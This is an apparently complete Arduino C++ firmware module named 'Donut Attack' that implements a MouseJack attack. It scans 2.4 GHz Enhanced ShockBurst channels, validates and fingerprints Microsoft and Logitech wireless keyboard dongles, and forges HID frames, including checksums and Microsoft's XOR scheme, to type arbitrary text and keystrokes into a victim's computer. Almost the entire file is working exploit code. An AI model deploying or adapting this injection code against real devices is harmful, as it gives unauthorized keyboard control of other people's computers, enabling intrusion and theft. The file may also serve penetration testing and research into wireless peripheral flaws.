// Donut Attack -- MouseJack scan + HID injection (see donut_mj.h).
#if defined(DONUT_ATTACK)
#include "donut_mj.h"
#include "rf_hat.h"
#include <Arduino.h>
#include <string.h>

namespace DonutMj {

// ---- HID keycodes (USB HID usage table) ---------------------------------
static const uint8_t K_NONE = 0x00;
static const uint8_t K_A = 0x04;
static const uint8_t K_1 = 0x1E, K_2 = 0x1F, K_3 = 0x20, K_4 = 0x21, K_5 = 0x22;
static const uint8_t K_6 = 0x23, K_7 = 0x24, K_8 = 0x25, K_9 = 0x26, K_0 = 0x27;
static const uint8_t K_ENTER = 0x28, K_TAB = 0x2B, K_SPACE = 0x2C;
static const uint8_t K_MINUS = 0x2D, K_EQUAL = 0x2E, K_LBRACKET = 0x2F, K_RBRACKET = 0x30;
static const uint8_t K_BSLASH = 0x31, K_SEMI = 0x33, K_QUOTE = 0x34, K_GRAVE = 0x35;
static const uint8_t K_COMMA = 0x36, K_DOT = 0x37, K_SLASH = 0x38;
static const uint8_t MOD_NONE = 0x00, MOD_LSHIFT = 0x02;

struct HidKey {
    uint8_t mod, key;
};

// ASCII 0x20..0x7E -> {modifier, keycode}. Matches the US layout. (Same table
// as Bastille/Bruce; only printable ASCII, which is all a preset payload uses.)
static const HidKey ASCII_HID[] = {
    {MOD_NONE, K_SPACE},     {MOD_LSHIFT, K_1},       {MOD_LSHIFT, K_QUOTE},   {MOD_LSHIFT, K_3}, // sp ! " #
    {MOD_LSHIFT, K_4},       {MOD_LSHIFT, K_5},       {MOD_LSHIFT, K_7},       {MOD_NONE, K_QUOTE}, // $ % & '
    {MOD_LSHIFT, K_9},       {MOD_LSHIFT, K_0},       {MOD_LSHIFT, K_8},       {MOD_LSHIFT, K_EQUAL}, // ( ) * +
    {MOD_NONE, K_COMMA},     {MOD_NONE, K_MINUS},     {MOD_NONE, K_DOT},       {MOD_NONE, K_SLASH}, // , - . /
    {MOD_NONE, K_0},         {MOD_NONE, K_1},         {MOD_NONE, K_2},         {MOD_NONE, K_3}, // 0 1 2 3
    {MOD_NONE, K_4},         {MOD_NONE, K_5},         {MOD_NONE, K_6},         {MOD_NONE, K_7}, // 4 5 6 7
    {MOD_NONE, K_8},         {MOD_NONE, K_9},         {MOD_LSHIFT, K_SEMI},    {MOD_NONE, K_SEMI}, // 8 9 : ;
    {MOD_LSHIFT, K_COMMA},   {MOD_NONE, K_EQUAL},     {MOD_LSHIFT, K_DOT},     {MOD_LSHIFT, K_SLASH}, // < = > ?
    {MOD_LSHIFT, K_2},       {MOD_LSHIFT, K_A},       {MOD_LSHIFT, K_A + 1},   {MOD_LSHIFT, K_A + 2}, // @ A B C
    {MOD_LSHIFT, K_A + 3},   {MOD_LSHIFT, K_A + 4},   {MOD_LSHIFT, K_A + 5},   {MOD_LSHIFT, K_A + 6}, // D E F G
    {MOD_LSHIFT, K_A + 7},   {MOD_LSHIFT, K_A + 8},   {MOD_LSHIFT, K_A + 9},   {MOD_LSHIFT, K_A + 10}, // H I J K
    {MOD_LSHIFT, K_A + 11},  {MOD_LSHIFT, K_A + 12},  {MOD_LSHIFT, K_A + 13},  {MOD_LSHIFT, K_A + 14}, // L M N O
    {MOD_LSHIFT, K_A + 15},  {MOD_LSHIFT, K_A + 16},  {MOD_LSHIFT, K_A + 17},  {MOD_LSHIFT, K_A + 18}, // P Q R S
    {MOD_LSHIFT, K_A + 19},  {MOD_LSHIFT, K_A + 20},  {MOD_LSHIFT, K_A + 21},  {MOD_LSHIFT, K_A + 22}, // T U V W
    {MOD_LSHIFT, K_A + 23},  {MOD_LSHIFT, K_A + 24},  {MOD_LSHIFT, K_A + 25},  {MOD_NONE, K_LBRACKET}, // X Y Z [
    {MOD_NONE, K_BSLASH},    {MOD_NONE, K_RBRACKET},  {MOD_LSHIFT, K_6},       {MOD_LSHIFT, K_MINUS}, // \ ] ^ _
    {MOD_NONE, K_GRAVE},     {MOD_NONE, K_A},         {MOD_NONE, K_A + 1},     {MOD_NONE, K_A + 2}, // ` a b c
    {MOD_NONE, K_A + 3},     {MOD_NONE, K_A + 4},     {MOD_NONE, K_A + 5},     {MOD_NONE, K_A + 6}, // d e f g
    {MOD_NONE, K_A + 7},     {MOD_NONE, K_A + 8},     {MOD_NONE, K_A + 9},     {MOD_NONE, K_A + 10}, // h i j k
    {MOD_NONE, K_A + 11},    {MOD_NONE, K_A + 12},    {MOD_NONE, K_A + 13},    {MOD_NONE, K_A + 14}, // l m n o
    {MOD_NONE, K_A + 15},    {MOD_NONE, K_A + 16},    {MOD_NONE, K_A + 17},    {MOD_NONE, K_A + 18}, // p q r s
    {MOD_NONE, K_A + 19},    {MOD_NONE, K_A + 20},    {MOD_NONE, K_A + 21},    {MOD_NONE, K_A + 22}, // t u v w
    {MOD_NONE, K_A + 23},    {MOD_NONE, K_A + 24},    {MOD_NONE, K_A + 25},    {MOD_LSHIFT, K_LBRACKET}, // x y z {
    {MOD_LSHIFT, K_BSLASH},  {MOD_LSHIFT, K_RBRACKET},{MOD_LSHIFT, K_GRAVE}, // | } ~
};
static bool asciiToHid(char c, HidKey &out) {
    if (c < 0x20 || c > 0x7E) return false;
    out = ASCII_HID[c - 0x20];
    return out.key != K_NONE;
}

// ---- target table -------------------------------------------------------
static Target s_targets[MAX_TARGETS];
static int s_count = 0;
static int s_ch = 2;
static uint16_t s_msSeq = 0;

int targetCount() { return s_count; }
const Target &target(int i) {
    static Target empty;
    if (i < 0 || i >= s_count) return empty;
    return s_targets[i];
}
const char *typeLabel(uint8_t t) {
    switch (t) {
    case MICROSOFT: return "MS";
    case MS_CRYPT: return "MS*";
    case LOGITECH: return "LOGI";
    default: return "??";
    }
}

static int findTarget(const uint8_t *addr) {
    for (int i = 0; i < s_count; i++)
        if (memcmp(s_targets[i].addr, addr, 5) == 0) return i;
    return -1;
}
static void addTarget(const uint8_t *addr, uint8_t ch, uint8_t type) {
    int idx = findTarget(addr);
    if (idx >= 0) {
        s_targets[idx].channel = ch;
        return;
    }
    if (s_count >= MAX_TARGETS) return;
    memcpy(s_targets[s_count].addr, addr, 5);
    s_targets[s_count].channel = ch;
    s_targets[s_count].type = type;
    s_count++;
}

// ---- ESB validation + fingerprint (CRC16-CCITT) -------------------------
static uint16_t crcUpdate(uint16_t crc, uint8_t byte, uint8_t bits) {
    crc ^= (uint16_t)byte << 8;
    while (bits--) {
        if (crc & 0x8000) crc = (crc << 1) ^ 0x1021;
        else crc <<= 1;
    }
    return crc & 0xFFFF;
}

static void fingerprintPayload(const uint8_t *p, uint8_t size, const uint8_t *addr, uint8_t ch) {
    // Microsoft: 19-byte frames.
    if (size == 19) {
        if (p[0] == 0x08 && p[6] == 0x40) {
            addTarget(addr, ch, MICROSOFT);
            return;
        }
        if (p[0] == 0x0A) {
            addTarget(addr, ch, MS_CRYPT);
            return;
        }
    }
    // Logitech: first byte 0x00, then type byte.
    if (p[0] == 0x00) {
        bool logi = false;
        if (size == 10 && (p[1] == 0xC2 || p[1] == 0x4F)) logi = true;
        if (size == 22 && p[1] == 0xD3) logi = true;
        if (size == 5 && p[1] == 0x40) logi = true;
        if (logi) addTarget(addr, ch, LOGITECH);
    }
}

// Validate a 32-byte promiscuous capture as an ESB packet and, if the CRC
// checks out, extract the 5-byte address + payload and fingerprint it.
static void fingerprint(const uint8_t *rawBuf, uint8_t size, uint8_t ch) {
    if (size < 10) return;
    uint8_t buf[37];
    if (size > 37) size = 37;

    for (int offset = 0; offset < 2; offset++) {
        memcpy(buf, rawBuf, size);
        if (offset == 1) {
            // 1-bit right shift handles the other preamble alignment (0xAA/0x55).
            for (int x = size - 1; x >= 0; x--) {
                if (x > 0) buf[x] = (buf[x - 1] << 7) | (buf[x] >> 1);
                else buf[x] = buf[x] >> 1;
            }
        }
        uint8_t payloadLength = buf[5] >> 2;
        if (payloadLength == 0 || payloadLength > (size - 9)) continue;

        uint16_t crcGiven =
            ((uint16_t)buf[6 + payloadLength] << 9) | ((uint16_t)buf[7 + payloadLength] << 1);
        crcGiven = (crcGiven << 8) | (crcGiven >> 8);
        if (buf[8 + payloadLength] & 0x80) crcGiven |= 0x0100;

        uint16_t crcCalc = 0xFFFF;
        for (int x = 0; x < 6 + payloadLength; x++) crcCalc = crcUpdate(crcCalc, buf[x], 8);
        crcCalc = crcUpdate(crcCalc, buf[6 + payloadLength] & 0x80, 1);
        crcCalc = (crcCalc << 8) | (crcCalc >> 8);
        if (crcCalc != crcGiven) continue;

        uint8_t addr[5];
        memcpy(addr, buf, 5);
        uint8_t payload[32];
        for (int x = 0; x < payloadLength; x++)
            payload[x] = ((buf[6 + x] << 1) & 0xFF) | (buf[7 + x] >> 7);
        fingerprintPayload(payload, payloadLength, addr, ch);
        return;
    }
}

// ---- scanning (incremental) ---------------------------------------------
bool scanBegin() {
    s_count = 0;
    memset(s_targets, 0, sizeof(s_targets));
    s_ch = 2;
    return RfHat::beginMouseScan(s_ch);
}

int scanStep(int channels) {
    if (!RfHat::present()) return s_ch;
    for (int c = 0; c < channels; c++) {
        RfHat::sniffSetChannel(s_ch);
        for (int tries = 0; tries < 6; tries++) {
            delayMicroseconds(500);
            uint8_t buf[3 * 32];
            int n = RfHat::readSniff(buf, 3);
            for (int i = 0; i < n; i++) fingerprint(buf + i * 32, 32, (uint8_t)s_ch);
        }
        s_ch++;
        if (s_ch > 84) s_ch = 2; // ESB range; wrap to keep finding devices
    }
    return s_ch;
}

void scanEnd() { RfHat::stopRadio(); }

// ---- injection ----------------------------------------------------------
static void transmit(const uint8_t *frame, uint8_t len) { RfHat::mouseTx(frame, len, 5); }

static void logiFrame(uint8_t meta, const uint8_t *keys, uint8_t keysLen) {
    uint8_t frame[10];
    memset(frame, 0, sizeof(frame));
    frame[0] = 0x00;
    frame[1] = 0xC1;
    frame[2] = meta;
    for (uint8_t i = 0; i < keysLen && i < 6; i++) frame[3 + i] = keys[i];
    uint8_t cksum = 0;
    for (uint8_t i = 0; i < 9; i++) cksum += frame[i];
    frame[9] = (uint8_t)(0x100 - cksum); // two's-complement checksum
    transmit(frame, sizeof(frame));
}

static void logiWake(const Target &t) {
    if (t.type != LOGITECH) return;
    uint8_t hello[10] = {0x00, 0x4F, 0x00, 0x04, 0xB0, 0x10, 0x00, 0x00, 0x00, 0xED};
    transmit(hello, sizeof(hello));
    delay(12);
    uint8_t none = K_NONE;
    logiFrame(MOD_NONE, &none, 1);
    delay(8);
}

static void msChecksum(uint8_t *p, uint8_t size) {
    uint8_t c = 0;
    for (uint8_t i = 0; i < size - 1; i++) c ^= p[i];
    p[size - 1] = ~c;
}
static void msCrypt(uint8_t *p, uint8_t size, const uint8_t *addr) {
    for (uint8_t i = 4; i < size; i++) p[i] ^= addr[(i - 4) % 5];
}
static void msTransmit(const Target &t, uint8_t meta, uint8_t hid) {
    uint8_t frame[19];
    memset(frame, 0, sizeof(frame));
    frame[0] = 0x08;
    frame[4] = (uint8_t)(s_msSeq & 0xFF);
    frame[5] = (uint8_t)((s_msSeq >> 8) & 0xFF);
    frame[6] = 0x43;
    frame[7] = meta;
    frame[9] = hid;
    s_msSeq++;
    msChecksum(frame, sizeof(frame));
    if (t.type == MS_CRYPT) msCrypt(frame, sizeof(frame), t.addr);
    transmit(frame, sizeof(frame));
    delay(5);
    // key-up
    for (int n = 4; n < 18; n++) frame[n] = 0;
    frame[4] = (uint8_t)(s_msSeq & 0xFF);
    frame[5] = (uint8_t)((s_msSeq >> 8) & 0xFF);
    frame[6] = 0x43;
    s_msSeq++;
    msChecksum(frame, sizeof(frame));
    if (t.type == MS_CRYPT) msCrypt(frame, sizeof(frame), t.addr);
    transmit(frame, sizeof(frame));
    delay(5);
}

static void sendKey(const Target &t, uint8_t mod, uint8_t key) {
    if (t.type == MICROSOFT || t.type == MS_CRYPT) {
        msTransmit(t, mod, key);
    } else { // Logitech (and best-effort default)
        logiFrame(mod, &key, 1);
        delay(10);
        uint8_t none = K_NONE;
        logiFrame(MOD_NONE, &none, 1);
    }
}

void injectText(const Target &t, const char *text) {
    if (!RfHat::present() || !text) return;
    RfHat::beginMouseTx(t.addr, t.channel);
    if (t.type == LOGITECH) logiWake(t);
    if (t.type == MICROSOFT || t.type == MS_CRYPT) {
        s_msSeq = 0;
        for (int i = 0; i < 6; i++) {
            msTransmit(t, 0, 0);
            delay(2);
        }
    }
    for (const char *p = text; *p; p++) {
        HidKey k;
        char c = *p;
        if (c == '\n') {
            k.mod = MOD_NONE;
            k.key = K_ENTER;
        } else if (c == '\t') {
            k.mod = MOD_NONE;
            k.key = K_TAB;
        } else if (!asciiToHid(c, k)) {
            continue;
        }
        sendKey(t, k.mod, k.key);
        delay(10);
    }
    RfHat::stopRadio();
}

void blinkCapslock(const Target &t, int times) {
    if (!RfHat::present()) return;
    static const uint8_t K_CAPSLOCK = 0x39;
    RfHat::beginMouseTx(t.addr, t.channel);
    if (t.type == LOGITECH) logiWake(t);
    if (t.type == MICROSOFT || t.type == MS_CRYPT) {
        s_msSeq = 0;
        for (int i = 0; i < 6; i++) {
            msTransmit(t, 0, 0);
            delay(2);
        }
    }
    for (int i = 0; i < times; i++) {
        sendKey(t, MOD_NONE, K_CAPSLOCK);
        delay(120);
    }
    RfHat::stopRadio();
}

} // namespace DonutMj
#endif // DONUT_ATTACK
